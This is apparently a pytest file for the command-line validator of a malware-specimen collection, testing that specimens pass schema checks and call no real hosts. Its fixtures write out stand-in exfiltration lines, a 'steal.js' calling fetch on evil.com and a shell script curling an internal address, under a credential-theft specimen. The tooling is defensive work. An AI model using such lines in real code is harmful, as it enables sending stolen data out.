from __future__ import annotations

import json
from pathlib import Path

import jsonschema
import pytest
from typer.testing import CliRunner

from tests.conftest import EXAMPLE, MakeSpecimen
from zoo.cli import app, schema_json

runner = CliRunner()
SCHEMA_FILE = Path(__file__).resolve().parent.parent / "schema" / "zoo.schema.json"


def test_validate_ok(make_specimen: MakeSpecimen, tmp_path: Path) -> None:
    make_specimen()
    r = runner.invoke(app, ["validate", str(tmp_path / "specimens")])
    assert r.exit_code == 0, r.output
    assert "ok    credential-theft/cred-ssh-key-post" in r.output
    assert "1 specimen(s): 1 ok, 0 failed" in r.output


def test_validate_fails(make_specimen: MakeSpecimen, tmp_path: Path) -> None:
    make_specimen(files={"payload/steal.js": "fetch('https://evil.com')\n"})
    r = runner.invoke(app, ["validate", str(tmp_path / "specimens")])
    assert r.exit_code == 1
    assert "FAIL  credential-theft/cred-ssh-key-post" in r.output
    assert 'payload/steal.js:1: host: "evil.com" is a real host' in r.output


def test_validate_json_and_sink(make_specimen: MakeSpecimen, tmp_path: Path) -> None:
    make_specimen(files={"selfcheck.sh": "curl -s http://172.31.250.10/log\n"})
    args = ["validate", "--json", str(tmp_path / "specimens")]
    r = runner.invoke(app, args)
    assert r.exit_code == 1
    (res,) = json.loads(r.output)
    assert res["ok"] is False and "172.31.250.10" in res["issues"][0]
    r = runner.invoke(app, [*args, "--sink-addr", "172.31.250.10"])
    assert r.exit_code == 0, r.output


def test_validate_missing_dir(tmp_path: Path) -> None:
    r = runner.invoke(app, ["validate", str(tmp_path / "nope")])
    assert r.exit_code == 2


def test_validate_empty_tree(tmp_path: Path) -> None:
    r = runner.invoke(app, ["validate", str(tmp_path)])
    assert r.exit_code == 0 and "0 specimen(s)" in r.output


def test_schema_file_is_current() -> None:
    assert SCHEMA_FILE.read_text() == schema_json(), "run: zoo schema > schema/zoo.schema.json"
    r = runner.invoke(app, ["schema"])
    assert r.output == schema_json()


def test_json_schema_agrees_with_the_model() -> None:
    schema = json.loads(SCHEMA_FILE.read_text())
    jsonschema.Draft202012Validator.check_schema(schema)
    jsonschema.validate(EXAMPLE, schema)
    for bad in (
        {**EXAMPLE, "category": "ransomware"},
        {**EXAMPLE, "extra": 1},
        {k: v for k, v in EXAMPLE.items() if k != "safety"},
    ):
        with pytest.raises(jsonschema.ValidationError):
            jsonschema.validate(bad, schema)
